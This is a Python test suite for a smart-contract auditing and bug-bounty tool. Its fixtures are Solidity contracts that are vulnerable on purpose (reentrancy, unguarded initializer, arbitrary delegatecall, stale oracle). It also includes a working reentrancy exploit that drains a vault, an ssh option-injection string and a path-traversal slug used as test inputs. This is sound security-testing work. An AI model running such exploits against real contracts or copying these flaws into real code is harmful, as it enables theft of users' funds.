"""End-to-end verification tests for Slither AST analysis, Foundry `forge test` PoC repair loop,
access-control gating, contest repo ingestion (`scope.txt`, git clone), and Bounty AutoPilot mode."""

from __future__ import annotations

import subprocess
from pathlib import Path
from typing import Any

from fastapi.testclient import TestClient

from math_whiz import notifier
from math_whiz.bounty_repos import clone_bounty_repo, list_watched_bounty_repos, save_repo_scope
from math_whiz.cli import main as cli_main
from math_whiz.defi_auditor import audit_solidity_repo, audit_solidity_source
from math_whiz.defi_verifier import get_defi_toolchain_status, validate_poc_no_cheats
from math_whiz.engine import EngineCoordinator
from math_whiz.memory import ExperienceStore
from math_whiz.web import create_app


EXTENDED_VULN_CONTRACT = """
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20 {
    function balanceOf(address a) external view returns (uint256);
    function safeTransferFrom(address from, address to, uint256 amt) external;
}

contract ExtendedVulnProtocol {
    mapping(address => uint256) public balances;
    mapping(address => uint256) public deposits;
    address public owner;
    bool public initialized;

    function initialize(address newOwner) external {
        owner = newOwner;
    }

    function withdrawEth(uint256 amt) external {
        require(balances[msg.sender] >= amt, "bal");
        (bool ok, ) = msg.sender.call{value: amt}("");
        require(ok, "send");
        balances[msg.sender] -= amt;
    }

    function onFlashLoan(address initiator, address token, uint256 amount, uint256 fee, bytes calldata data) external returns (bytes32) {
        deposits[initiator] += amount;
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function depositToken(IERC20 tok, uint256 amount) external {
        tok.safeTransferFrom(msg.sender, address(this), amount);
        deposits[msg.sender] += amount;
    }

    function borrowWithSpot(address pair, uint256 collateral) external returns (uint256) {
        (uint112 r0, uint112 r1, ) = IUniswapV2Pair(pair).getReserves();
        return (collateral * uint256(r1)) / uint256(r0);
    }

    function getOraclePrice(address feed) external view returns (int256) {
        (, int256 answer, , , ) = IAggregator(feed).latestRoundData();
        return answer;
    }

    function execPlugin(address target, bytes calldata data) external {
        (bool ok, ) = target.delegatecall(data);
        require(ok);
    }

    function adminPack(uint256 val) external onlyOwner returns (uint64) {
        return uint64(val);
    }

    modifier onlyOwner() {
        require(msg.sender == owner);
        _;
    }
}
"""

EXTENDED_SAFE_CONTRACT = """
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract ExtendedSafeProtocol {
    mapping(address => uint256) public balances;
    mapping(address => uint256) public deposits;
    bool private _locked;
    bool public initialized;
    address public lender;

    modifier nonReentrant() {
        require(!_locked, "reentrant");
        _locked = true;
        _;
        _locked = false;
    }

    modifier initializer() {
        require(!initialized, "init");
        initialized = true;
        _;
    }

    function initialize() external initializer {
        lender = msg.sender;
    }

    function withdrawEth(uint256 amt) external nonReentrant {
        require(balances[msg.sender] >= amt, "bal");
        balances[msg.sender] -= amt;
        (bool ok, ) = msg.sender.call{value: amt}("");
        require(ok, "send");
    }

    function onFlashLoan(address initiator, address, uint256 amount, uint256, bytes calldata) external returns (bytes32) {
        require(msg.sender == lender, "unauth");
        require(initiator == address(this), "bad init");
        deposits[initiator] += amount;
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function depositToken(address tok, uint256 amount) external {
        uint256 balBefore = IERC20(tok).balanceOf(address(this));
        IERC20(tok).safeTransferFrom(msg.sender, address(this), amount);
        uint256 received = IERC20(tok).balanceOf(address(this)) - balBefore;
        deposits[msg.sender] += received;
    }

    function getOraclePrice(address feed) external view returns (int256) {
        (, int256 answer, , uint256 updatedAt, ) = IAggregator(feed).latestRoundData();
        require(answer > 0 && block.timestamp - updatedAt <= 3600, "stale");
        return answer;
    }
}
"""

REAL_FOUNDRY_REENTRANCY_SOL = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract EtherVault {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "empty");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "transfer failed");
        balances[msg.sender] = 0;
    }
}
"""


def test_extended_13_detectors_access_gate_and_anticheat_validator() -> None:
    """Verify all new real-world DeFi detectors, admin gating, hardened safety & anti-cheat checks."""
    rep = audit_solidity_source(EXTENDED_VULN_CONTRACT, file_path="ExtendedVuln.sol")
    cats = {f.category: f for f in rep.findings}
    for req_cat in (
        "unprotected_initializer",
        "reentrancy_cei",
        "unvalidated_callback",
        "fee_on_transfer_mismatch",
        "spot_oracle_manipulation",
        "stale_chainlink_oracle",
        "arbitrary_delegatecall",
        "unsafe_downcast",
    ):
        assert req_cat in cats, f"Missing detector: {req_cat} (got {list(cats)})"

    # Admin-only function is flagged access_gated and downgraded to Low
    assert cats["unsafe_downcast"].access_gated is True
    assert cats["unsafe_downcast"].severity == "Low"
    assert cats["reentrancy_cei"].access_gated is False
    assert cats["reentrancy_cei"].severity == "High"

    rep_safe = audit_solidity_source(EXTENDED_SAFE_CONTRACT, file_path="ExtendedSafe.sol")
    assert len(rep_safe.findings) == 0, f"Unexpected false positives on safe contract: {rep_safe.findings}"
    assert len(rep_safe.safe_checks) >= 4

    # Anti-cheat validator catches vm.store & vm.prank(owner)
    assert validate_poc_no_cheats(
        "pragma solidity ^0.8.20;\ncontract T { function testX() public { vm.store(address(1), 0, 0); assertEq(1,1); new T(); } }"
    )[0] is False
    assert validate_poc_no_cheats(
        "pragma solidity ^0.8.20;\ncontract T { function testX() public { vm.prank(owner); assertEq(1,1); new T(); } }"
    )[0] is False
    assert validate_poc_no_cheats(
        "pragma solidity ^0.8.20;\ncontract T { function testX() public { EtherVault v = new EtherVault(); assertGt(address(v).balance, 0); } }"
    )[0] is True


def test_live_foundry_slither_closed_loop_repair_and_bounty_repo_pipeline(tmp_path: Path, monkeypatch) -> None:
    """Execute real `forge build`/`forge test` + `slither` + multi-round PoC repair on a live Foundry repo."""
    tools = get_defi_toolchain_status()
    assert tools["ready_for_foundry"], "Foundry `forge` must be installed"
    assert tools["ready_for_slither"], "Slither + Solc must be installed"

    # Create a real local Git + Foundry contest repo
    upstream_repo = tmp_path / "upstream_vault"
    (upstream_repo / "src").mkdir(parents=True)
    (upstream_repo / "test").mkdir(parents=True)
    (upstream_repo / "foundry.toml").write_text(
        "[profile.default]\nsrc = 'src'\nout = 'out'\ntest = 'test'\nsolc = '0.8.24'\n",
        encoding="utf-8",
    )
    (upstream_repo / "src" / "EtherVault.sol").write_text(REAL_FOUNDRY_REENTRANCY_SOL, encoding="utf-8")
    (upstream_repo / "src" / "IgnoredHelper.sol").write_text(
        "pragma solidity ^0.8.20;\ncontract IgnoredHelper { function ping() external pure returns (uint256) { return 1; } }\n",
        encoding="utf-8",
    )
    subprocess.run(["git", "init"], cwd=upstream_repo, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.email", "ci@mathwhiz.local"], cwd=upstream_repo, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.name", "CI"], cwd=upstream_repo, check=True, capture_output=True)
    subprocess.run(["git", "add", "."], cwd=upstream_repo, check=True, capture_output=True)
    subprocess.run(["git", "commit", "-m", "initial vault"], cwd=upstream_repo, check=True, capture_output=True)

    watch_dir = tmp_path / "bounty_repos"
    poc_dir = tmp_path / "bounty_pocs"
    cloned = clone_bounty_repo(
        str(upstream_repo),
        watch_dir=watch_dir,
        scope_text="src/EtherVault.sol",
        verify_build=True,
    )
    assert cloned["ok"] is True
    assert cloned["is_foundry"] is True
    assert cloned["in_scope_files"] == 1
    assert cloned["forge_build_ok"] is True

    # Two-round closed-loop PoC generator: Round 1 intentional compiler error -> Round 2 real draining exploit!
    seen_rounds: list[dict[str, Any]] = []

    def valid_two_round_generator(ctx: dict[str, Any]) -> dict[str, Any]:
        seen_rounds.append({"round": ctx["round"], "had_prior_error": bool(ctx["prior_error"])})
        rel_imp = ctx["relative_import_from_test"]
        if ctx["round"] == 1:
            return {
                "exploitable": True,
                "title": "Reentrancy Drain Attempt 1",
                "poc_solidity": (
                    f'// SPDX-License-Identifier: MIT\npragma solidity ^0.8.20;\nimport "{rel_imp}";\n'
                    "contract BrokenTest {\n"
                    "    function test_exploit() public {\n"
                    "        EtherVault v = new EtherVault();\n"
                    "        UNDEFINED_VAR = 1;\n"
                    "        assertEq(address(v) != address(0), true);\n"
                    "    }\n"
                    "    function assertEq(bool a, bool b) internal pure { require(a == b); }\n"
                    "}\n"
                ),
            }
        assert "DeclarationError" in ctx["prior_error"] or "UNDEFINED_VAR" in ctx["prior_error"] or ctx["prior_error"]
        return {
            "exploitable": True,
            "title": "EtherVault Reentrancy Full Pool Drain",
            "severity": "High",
            "summary": "Unprotected external call before balances[msg.sender] = 0 lets attacker drain victim ETH via receive().",
            "poc_solidity": (
                f"// SPDX-License-Identifier: MIT\n"
                f"pragma solidity ^0.8.20;\n"
                f'import "{rel_imp}";\n\n'
                "interface Vm { function deal(address, uint256) external; }\n\n"
                "contract Attacker {\n"
                "    EtherVault public vault;\n"
                "    constructor(EtherVault _v) { vault = _v; }\n"
                "    function attack() external payable {\n"
                "        vault.deposit{value: msg.value}();\n"
                "        vault.withdraw();\n"
                "    }\n"
                "    receive() external payable {\n"
                "        if (address(vault).balance >= 1 ether) {\n"
                "            vault.withdraw();\n"
                "        }\n"
                "    }\n"
                "}\n\n"
                "contract EtherVaultPoC_Test {\n"
                '    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));\n'
                "    function test_exploit() public {\n"
                "        EtherVault vault = new EtherVault();\n"
                "        vault.deposit{value: 3 ether}();\n"
                "        Attacker atk = new Attacker(vault);\n"
                "        vm.deal(address(atk), 1 ether);\n"
                "        uint256 beforeBal = address(atk).balance;\n"
                "        atk.attack{value: 1 ether}();\n"
                "        assertTrue(address(atk).balance > beforeBal + 2 ether);\n"
                "        assertEq(address(vault).balance, 0);\n"
                "    }\n"
                "    function assertTrue(bool ok) internal pure { require(ok, 'assertTrue'); }\n"
                "    function assertEq(uint256 a, uint256 b) internal pure { require(a == b, 'assertEq'); }\n"
                "}\n"
            ),
        }

    repo_path = Path(cloned["path"])
    rep = audit_solidity_repo(
        repo_path,
        run_slither=True,
        verify_with_forge=True,
        max_forge_targets=2,
        poc_generator=valid_two_round_generator,
    )
    assert rep.scope_source == "scope.txt"
    assert rep.files_scanned == 1
    assert rep.poc_verified_count >= 1
    assert rep.slither_findings_count >= 1
    assert len(seen_rounds) == 2 and seen_rounds[1]["had_prior_error"] is True
    assert not list((repo_path / "test").glob("__mathwhiz_verify_*"))

    vf = [f for f in rep.findings if f.poc_verified][0]
    assert vf.verification_stage == "forge_verified"
    assert vf.severity == "High"
    assert "[PASS]" in vf.poc_execution_log

    # Test watched repo scanner + urgent alert dispatch + DB exploit trace + Bounty AutoPilot mode
    monkeypatch.setenv("PYTEST_CURRENT_TEST", "1")
    db_path = tmp_path / "bounty.db"
    ckpt_dir = tmp_path / "ckpts"
    store = ExperienceStore(db_path)
    notifier.save_alert_config(store, {"bounty_watch_dir": str(watch_dir), "bounty_poc_dir": str(poc_dir)})
    scan = notifier.scan_watched_bounty_repos(store, deep_verify=True, poc_generator=valid_two_round_generator)
    assert scan["repos_scanned"] == 1
    assert scan["poc_verified_count"] >= 1
    assert scan["alerted_count"] >= 1
    alerts = store.list_money_alerts(limit=10)
    assert any("FORGE-VERIFIED" in a["title"] for a in alerts)
    # Recorded real exploit + Round 1->2 repair DPO pair into theorem_runs for SFT/LoRA learning
    real_runs = [r for r in store.list_theorem_runs(limit=10) if r["source"] == "defi_lab:real_forge_exploit"]
    assert real_runs and len(real_runs[0]["contrastive_pairs"]) >= 1
    # Also verify safe_triage dismissal records defi_lab:real_safe_triage
    from math_whiz.notifier import _record_teacher_audit_traces
    assert _record_teacher_audit_traces(
        store,
        str(repo_path),
        {"forge": {"teacher_traces": [{"kind": "safe_triage", "contract_name": "SafeContract", "file_path": "Safe.sol", "model": "glm-5.3", "prompt": "Audit SafeContract", "response_json": '{"exploitable": false, "summary": "nonReentrant"}'}]}},
    ) == 1
    assert any(r["source"] == "defi_lab:real_safe_triage" for r in store.list_theorem_runs(limit=10))

    # AutoPilot Bounty Focus Mode steers cycle 0 -> bounty_watch cleanly
    eng = EngineCoordinator(db_path=db_path, checkpoints_dir=ckpt_dir, auto_pilot=False, parallel_workers=1)
    assert eng._choose_curriculum_mode(store, cycle_idx=0)[0] != "bounty_watch"
    assert cli_main(["--db", str(db_path), "bounty-mode", "on"]) == 0
    assert eng._choose_curriculum_mode(store, cycle_idx=0)[0] == "bounty_watch"
    assert eng._choose_curriculum_mode(store, cycle_idx=1)[0] == "defi_lab"

    # Web API routes expose toolchain, repo list, scope & toggle
    app = create_app(db_path=db_path, checkpoints_dir=ckpt_dir, start_engine=False)
    with TestClient(app) as client:
        r_rep = client.get("/api/bounty/repos")
        assert r_rep.status_code == 200
        rj = r_rep.json()
        assert rj["toolchain"]["ready_for_foundry"] is True
        assert rj["bounty_focus"] is True
        assert len(rj["repos"]) == 1
        assert len(list_watched_bounty_repos(watch_dir)) == 1
        assert save_repo_scope(repo_path, "src/EtherVault.sol\nsrc/IgnoredHelper.sol")["in_scope_count"] == 2

    # Hyphenated GitHub URL validation & nested Sherlock contest layout (`sub/foundry.toml` + `README.md` scope)
    from math_whiz.bounty_repos import _SAFE_URL_RE
    from math_whiz.defi_verifier import discover_repo_scope

    assert _SAFE_URL_RE.match("https://github.com/sherlock-audit/2026-07-tare")
    assert not _SAFE_URL_RE.match("-oProxyCommand=evil")
    sherlock_dir = tmp_path / "sherlock_nested"
    (sherlock_dir / "proj-contracts" / "src").mkdir(parents=True)
    (sherlock_dir / "proj-contracts" / "foundry.toml").write_text("[profile.default]\nsrc='src'\n", encoding="utf-8")
    (sherlock_dir / "proj-contracts" / "src" / "Pool.sol").write_text("pragma solidity ^0.8.20;\ncontract Pool {}\n", encoding="utf-8")
    (sherlock_dir / "README.md").write_text("# Audit scope\n- [Pool.sol](proj-contracts/src/Pool.sol)\n", encoding="utf-8")
    sc = discover_repo_scope(sherlock_dir)
    assert sc["is_foundry"] is True
    assert sc["scope_source"] == "README.md"
    assert len(sc["files"]) == 1


def test_live_bounty_feed_filter_rank_autofill_and_web_routes(tmp_path: Path, monkeypatch) -> None:
    """Verify Cantina/Sherlock live catalog filtering, auto-fill cloning with `.bounty_meta.json`, and Web UI sync routes."""
    from math_whiz import bounty_feed

    fake_cantina_bounties = [
        {
            "id": "b1",
            "name": "Mega Protocol",
            "status": "live",
            "totalRewardPot": "15500000",
            "currencyCode": "USDC",
            "url": "https://cantina.xyz/bounties/b1",
            "instructions": "See https://github.com/d-xo/weird-erc20 and https://github.com/org/mega-core",
        },
        {
            "id": "b2",
            "name": "SweetSpot Vaults",
            "status": "live",
            "totalRewardPot": "250000",
            "currencyCode": "USDC",
            "url": "https://cantina.xyz/bounties/b2",
            "instructions": "Ignore https://github.com/org/public-docs and audit https://github.com/org/earn-vault-contracts",
        },
    ]
    fake_cantina_contests = [
        {
            "id": "c1",
            "name": "Active Launch Contest",
            "status": "live",
            "totalRewardPot": "50000",
            "currencyCode": "USDC",
            "url": "https://cantina.xyz/competitions/c1",
            "instructions": "Repo: https://github.com/org/live-launch-contracts",
        },
        {
            "id": "c_done",
            "name": "Ended Contest",
            "status": "complete",
            "totalRewardPot": "900000",
            "instructions": "https://github.com/org/ended-contracts",
        },
    ]

    def fake_get_json(url: str, *, timeout_s: float = 12.0):
        if "bounties" in url:
            return fake_cantina_bounties
        if "competitions" in url:
            return fake_cantina_contests
        return {"items": []}

    monkeypatch.setattr(bounty_feed, "_http_get_json", fake_get_json)
    cat = bounty_feed.fetch_live_bounty_catalog()
    assert cat["count"] == 3
    # Live timed contest ranked #1, sweet-spot $250k #2, $15.5M mega #3; weird-erc20 & public-docs skipped
    assert cat["programs"][0]["name"] == "Active Launch Contest"
    assert cat["programs"][1]["primary_repo"] == "https://github.com/org/earn-vault-contracts"
    assert cat["programs"][2]["primary_repo"] == "https://github.com/org/mega-core"

    # Build a fake local upstream git repo to test `auto_fill_bounty_repos` cleanly without internet clone
    src_repo = tmp_path / "src_live_vault"
    (src_repo / "src").mkdir(parents=True)
    (src_repo / "src" / "Vault.sol").write_text("pragma solidity ^0.8.20;\ncontract Vault {}\n", encoding="utf-8")
    watch_dir = tmp_path / "bounty_repos"

    def fake_clone(url: str, *, watch_dir: str | Path, name: str = "", **_kw):
        if "mega-core" in url:
            # Simulate a non-Solidity Rust/docs repo with 0 `.sol` files that must be pruned
            empty_dest = Path(watch_dir) / name
            empty_dest.mkdir(parents=True, exist_ok=True)
            return {"ok": True, "action": "cloned", "name": name, "path": str(empty_dest), "in_scope_files": 0, "is_foundry": False}
        dest = Path(watch_dir) / name
        (dest / "src").mkdir(parents=True, exist_ok=True)
        (dest / "src" / "Vault.sol").write_text("pragma solidity ^0.8.20;\ncontract Vault {}\n", encoding="utf-8")
        return {"ok": True, "action": "cloned", "name": name, "path": str(dest), "in_scope_files": 1, "is_foundry": True}

    store = ExperienceStore(tmp_path / "feed.db")
    sync = bounty_feed.auto_fill_bounty_repos(store, watch_dir=watch_dir, max_repos=2, clone_fn=fake_clone)
    assert sync["cloned_count"] == 2
    assert not (watch_dir / "mega-core").exists()
    repos = list_watched_bounty_repos(watch_dir)
    assert len(repos) == 2
    assert any(r["bounty_meta"].get("platform") == "Cantina" for r in repos)

    app = create_app(db_path=tmp_path / "feed.db", checkpoints_dir=tmp_path / "ckpts", start_engine=False)
    with TestClient(app) as client:
        html = client.get("/").text
        assert "syncLiveBountiesUI" in html
        r_cat = client.get("/api/bounty/catalog")
        assert r_cat.status_code == 200 and r_cat.json()["count"] == 3


def test_run_subprocess_timeout_kills_process_tree_without_hanging(tmp_path: Path) -> None:
    """_run_subprocess must return promptly on timeout even when grandchildren inherit stdio pipes."""
    import sys
    import time
    from math_whiz.defi_verifier import _run_subprocess

    script = (
        "import subprocess, sys, time\n"
        "p = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(15)'])\n"
        "time.sleep(15)\n"
    )
    t0 = time.perf_counter()
    rc, _out, err = _run_subprocess([sys.executable, "-c", script], cwd=tmp_path, timeout_s=0.6)
    elapsed = time.perf_counter() - t0
    assert rc == -1
    assert "TIMEOUT" in err
    assert elapsed < 4.5


def test_verify_repo_exploits_skips_llm_on_unbuilt_repo_and_prefers_skip_flag(tmp_path: Path, monkeypatch) -> None:
    """verify_repo_exploits_with_forge should try `--skip` first, skip LLM on failed builds, and fallback if `--skip` is unsupported."""
    from math_whiz import defi_verifier as dv
    from math_whiz.defi_auditor import DeFiFinding

    repo = tmp_path / "unbuilt_repo"
    (repo / "src").mkdir(parents=True)
    sol = repo / "src" / "Vault.sol"
    sol.write_text("pragma solidity ^0.8.20;\ncontract Vault { function withdraw() external {} }\n", encoding="utf-8")
    (repo / "foundry.toml").write_text("[profile.default]\nsrc = 'src'\n", encoding="utf-8")

    finding = DeFiFinding(
        finding_id="Z3-VAULT-1",
        title="Unprotected withdraw",
        severity="High",
        category="access_control",
        file_path=str(sol),
        contract_name="Vault",
        function_name="withdraw",
        line=2,
        verified_by_z3=True,
        z3_witness={"status": "sat"},
        summary="Withdraw missing access control",
        economic_impact="Drain",
        fix_recommendation="Add owner check",
        foundry_poc="",
        lean4_invariant="",
    )

    seen_cmds: list[list[str]] = []

    def fake_run_fail(cmd, *, cwd, timeout_s=60.0, env=None):
        seen_cmds.append(list(cmd))
        return 1, "", "Error: Compiler error in src/Vault.sol"

    monkeypatch.setattr(
        dv,
        "get_defi_toolchain_status",
        lambda: {"forge": "forge", "cast": None, "anvil": None, "slither": None, "solc": None},
    )
    monkeypatch.setattr(dv, "_run_subprocess", fake_run_fail)

    def _boom(*_args, **_kwargs):
        raise AssertionError("_call_audit_llm should not be called when forge_build_ok is False")

    monkeypatch.setattr(dv, "_call_audit_llm", _boom)

    res = dv.verify_repo_exploits_with_forge(repo, static_findings=[finding], max_targets=2)
    assert seen_cmds == [["forge", "build", "--skip", "*/test/*", "*/script/*"]]
    assert res["build_ok"] is False
    assert res["reason"] == "forge_build_failed"
    assert res["targets_attempted"] == 0
    assert res["attempted_files"] == []

    # Fallback when an older forge binary rejects `--skip`
    fallback_cmds: list[list[str]] = []

    def fake_run_old_forge(cmd, *, cwd, timeout_s=60.0, env=None):
        fallback_cmds.append(list(cmd))
        if "--skip" in cmd:
            return 2, "", "error: unexpected argument '--skip' found"
        return 0, "Compiler run successful", ""

    monkeypatch.setattr(dv, "_run_subprocess", fake_run_old_forge)
    res2 = dv.verify_repo_exploits_with_forge(
        repo,
        static_findings=[finding],
        max_targets=1,
        poc_generator=lambda _ctx: {"exploitable": False, "summary": "Guarded in full check"},
    )
    assert fallback_cmds == [
        ["forge", "build", "--skip", "*/test/*", "*/script/*"],
        ["forge", "build"],
    ]
    assert res2["build_ok"] is True
    assert res2["reason"] == "ok"
    assert res2["targets_attempted"] == 1


def test_delegatecall_multicall_static_revert_and_abstract_false_positives(tmp_path: Path) -> None:
    """Self-multicall, unconditional-revert delegatecall helpers, and abstract-only files must not report fake exploits."""
    from math_whiz import defi_verifier as dv

    safe_helpers = """
    // SPDX-License-Identifier: MIT
    pragma solidity ^0.8.25;

    abstract contract Multicallable {
        function multicall(bytes[] calldata data) external {
            for (uint256 i; i < data.length; ++i) {
                (bool ok, bytes memory ret) = address(this).delegatecall(data[i]);
                if (!ok) {
                    assembly { revert(add(32, ret), mload(ret)) }
                }
            }
        }
    }

    abstract contract StaticDelegateCallable {
        function staticDelegateCall(address target, bytes calldata data) external {
            (bool ok, bytes memory ret) = target.delegatecall(data);
            bytes memory revertData = abi.encode(ok, ret);
            assembly { revert(add(32, revertData), mload(revertData)) }
        }
    }
    """
    rep = audit_solidity_source(safe_helpers, file_path="Helpers.sol")
    assert all(f.category != "arbitrary_delegatecall" for f in rep.findings), rep.findings
    assert len(rep.safe_checks) >= 2

    # Abstract-only contracts must not be selected as standalone Forge exploit targets
    repo = tmp_path / "repo"
    (repo / "src").mkdir(parents=True)
    helper_file = repo / "src" / "Multicallable.sol"
    helper_file.write_text(safe_helpers, encoding="utf-8")
    ranked = dv._rank_verification_targets(
        repo,
        [],
        [{"detector": "delegatecall", "severity": "High", "file_path": str(helper_file), "contract_name": "Multicallable", "function_name": "multicall", "description": "delegatecall"}],
        scope_files=[helper_file],
        max_targets=3,
    )
    assert ranked == []

    # Synthetic subclass mutator harnesses must be rejected by anti-cheat PoC validator
    fake_poc = """
    // SPDX-License-Identifier: MIT
    pragma solidity ^0.8.25;
    contract VulnerableContract is Multicallable {
        uint256 public value;
        function setValue(uint256 v) external { value = v; }
    }
    contract ExploitTest {
        function testExploit() public {
            VulnerableContract t = new VulnerableContract();
            t.setValue(42);
            assertEq(t.value(), 42);
        }
    }
    """
    ok, reason = validate_poc_no_cheats(fake_poc, target_contract="Multicallable")
    assert ok is False
    assert "subclass" in reason.lower()


def test_downcast_filters_selectors_and_timestamps_and_catches_real_narrowing() -> None:
    """Selectors and >=48-bit timestamps must not emit unsafe_downcast false positives."""
    sol = """
    // SPDX-License-Identifier: MIT
    pragma solidity ^0.8.25;
    interface IERC20 { function transfer(address, uint256) external returns (bool); }
    contract CastChecks {
        function okSelector(bytes calldata data) external pure returns (uint32) {
            return uint32(bytes4(data)) ^ uint32(IERC20.transfer.selector);
        }
        function okTimestamp() external view returns (uint64, uint48) {
            return (uint64(block.timestamp), uint48(block.number));
        }
        function riskyAmountCast(uint256 amount) external pure returns (uint128) {
            return uint128(amount);
        }
    }
    """
    rep = audit_solidity_source(sol, file_path="CastChecks.sol")
    downcasts = [f for f in rep.findings if f.category == "unsafe_downcast"]
    assert len(downcasts) == 1
    assert downcasts[0].function_name == "riskyAmountCast"


def test_validate_poc_no_cheats_rejects_comment_only_target_and_arithmetic_stubs() -> None:
    """Arithmetic-only PoCs mentioning the target only inside comments must be rejected."""
    stub_poc = """
    // SPDX-License-Identifier: MIT
    pragma solidity ^0.8.25;
    contract ExploitTest {
        // Simulates TargetVault fee mismatch without importing TargetVault
        function testExploit() public pure {
            uint256 nominal = 10000;
            uint256 actualReceived = 9800;
            assert(actualReceived < nominal);
        }
    }
    """
    ok, reason = validate_poc_no_cheats(stub_poc, target_contract="TargetVault")
    assert ok is False
    assert "TargetVault" in reason


def test_fetch_live_bounty_catalog_parses_code4rena_and_sherlock_github_contests(monkeypatch) -> None:
    """fetch_live_bounty_catalog should include live Code4rena & Sherlock repos and drop judging/findings repos."""
    from math_whiz import bounty_feed as bf

    def fake_http_get(url: str, *, timeout_s: float = 10.0) -> Any:
        if "code-423n4/repos" in url:
            return [
                {
                    "name": "2026-12-acme-vault",
                    "html_url": "https://github.com/code-423n4/2026-12-acme-vault",
                    "pushed_at": "2026-12-19T12:00:00Z",
                    "archived": False,
                    "fork": False,
                    "description": "ACME ERC-4626 Vault audit",
                },
                {
                    "name": "2026-12-acme-vault-judging",
                    "html_url": "https://github.com/code-423n4/2026-12-acme-vault-judging",
                    "pushed_at": "2026-12-19T12:00:00Z",
                    "archived": False,
                    "fork": False,
                },
            ]
        if "sherlock-audit/repos" in url:
            return [
                {
                    "name": "2026-12-beta-lending",
                    "html_url": "https://github.com/sherlock-audit/2026-12-beta-lending",
                    "pushed_at": "2026-12-19T11:00:00Z",
                    "archived": False,
                    "fork": False,
                    "description": "Beta lending contest",
                },
                {
                    "name": "2026-12-beta-lending-findings",
                    "html_url": "https://github.com/sherlock-audit/2026-12-beta-lending-findings",
                    "pushed_at": "2026-12-19T11:00:00Z",
                    "archived": False,
                    "fork": False,
                },
            ]
        return {"programs": []}

    monkeypatch.setattr(bf, "_http_get_json", fake_http_get)
    cat = bf.fetch_live_bounty_catalog()
    names = [item["name"] for item in cat["programs"]]
    platforms = {item["platform"] for item in cat["programs"]}
    assert "2026-12-acme-vault" in names
    assert "2026-12-beta-lending" in names
    assert all("judging" not in n and "findings" not in n for n in names)
    assert "Code4rena" in platforms
    assert "Sherlock" in platforms


def test_client_pre_audit_cli_and_web_deliverables_and_foundry_fuzz(tmp_path: Path, monkeypatch) -> None:
    """pre-audit CLI and web routes should emit MD, HTML, compiling InvariantPreAudit.t.sol, and JSON."""
    import json
    from math_whiz import pre_audit as pa

    repo = tmp_path / "client_vault"
    (repo / "src").mkdir(parents=True)
    (repo / "test").mkdir(parents=True)
    (repo / "foundry.toml").write_text("[profile.default]\nsrc = 'src'\ntest = 'test'\n", encoding="utf-8")
    (repo / "src" / "SimpleVault.sol").write_text(
        """
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract SimpleVault {
    uint256 public totalAssets;
    uint256 public totalSupply;

    function deposit(uint256 assets) external returns (uint256 shares) {
        shares = totalSupply == 0 ? assets : (assets * totalSupply) / totalAssets;
        totalAssets += assets;
        totalSupply += shares;
    }

    function withdraw(uint256 shares) external returns (uint256 assets) {
        assets = totalSupply == 0 ? 0 : (shares * totalAssets) / totalSupply;
        totalAssets -= assets;
        totalSupply -= shares;
    }

    function convertToShares(uint256 assets) external view returns (uint256) {
        return totalSupply == 0 ? assets : (assets * totalSupply) / totalAssets;
    }
}
""".strip(),
        encoding="utf-8",
    )

    pre_dir = tmp_path / "pre_audits"
    monkeypatch.setattr(pa, "DEFAULT_PRE_AUDITS_DIR", pre_dir)
    monkeypatch.delenv("MATH_WHIZ_API_TOKEN", raising=False)
    monkeypatch.chdir(tmp_path)

    rc = cli_main(
        [
            "--db",
            str(tmp_path / "mw.db"),
            "--checkpoints",
            str(tmp_path / "ckpts"),
            "pre-audit",
            str(repo),
            "--protocol",
            "SimpleVault",
            "--client",
            "Acme Protocol",
            "--no-slither",
        ]
    )
    assert rc == 0

    dirs = list(pre_dir.glob("SimpleVault_*"))
    assert len(dirs) == 1
    out_pkg = dirs[0]
    for fname in ("PRE_AUDIT_REPORT.md", "PRE_AUDIT_REPORT.html", "InvariantPreAudit.t.sol", "report.json"):
        assert (out_pkg / fname).is_file(), f"missing {fname}"

    inv_code = (out_pkg / "InvariantPreAudit.t.sol").read_text(encoding="utf-8")
    assert "SimpleVault" in inv_code
    assert "testFuzz_SimpleVault_deposit_Bounded" in inv_code
    assert "testFuzz_MulBeforeDiv_ConservesPrecision" in inv_code
    report_data = json.loads((out_pkg / "report.json").read_text(encoding="utf-8"))
    assert report_data["protocol_name"] == "SimpleVault"
    assert report_data["files_scanned"] == 1
    if get_defi_toolchain_status().get("forge"):
        assert report_data["fuzz_execution"]["passed"] is True, report_data["fuzz_execution"]

    app = create_app(db_path=tmp_path / "web.db", checkpoints_dir=tmp_path / "ckpts", start_engine=False)
    with TestClient(app) as client:
        resp = client.post(
            "/api/bounty/pre-audit",
            json={
                "target_path": str(repo),
                "protocol_name": "SimpleVaultWeb",
                "client_name": "Acme Web",
                "run_slither": False,
                "verify_with_forge": False,
                "run_invariant_fuzz": False,
            },
        )
        assert resp.status_code == 200, resp.text
        payload = resp.json()
        assert payload["ok"] is True
        slug = payload["slug"]

        list_resp = client.get("/api/bounty/pre-audits")
        assert list_resp.status_code == 200
        assert any(p["slug"] == slug for p in list_resp.json()["packages"])

        html_resp = client.get(f"/api/bounty/pre-audits/{slug}/PRE_AUDIT_REPORT.html")
        assert html_resp.status_code == 200
        assert "SimpleVaultWeb" in html_resp.text

        sol_resp = client.get(f"/api/bounty/pre-audits/{slug}/InvariantPreAudit.t.sol")
        assert sol_resp.status_code == 200
        assert "SimpleVault" in sol_resp.text

        bad_file = client.get(f"/api/bounty/pre-audits/{slug}/secret.txt")
        assert bad_file.status_code == 400
        bad_slug = client.get("/api/bounty/pre-audits/..evil/PRE_AUDIT_REPORT.md")
        assert bad_slug.status_code == 400
